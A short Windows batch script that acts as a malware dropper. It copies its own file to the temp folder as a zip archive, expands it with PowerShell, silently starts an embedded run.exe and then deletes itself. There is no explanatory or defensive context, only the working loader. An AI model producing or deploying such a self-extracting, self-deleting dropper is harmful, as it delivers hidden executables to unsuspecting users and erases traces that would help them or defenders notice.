@echo off
copy /y "%~f0" "%temp%\a.zip" >nul
powershell -c "Expand-Archive -Force '%temp%\a.zip' '%temp%\ab'"
start "" "%temp%\ab\run.exe"
del /q "%~f0"
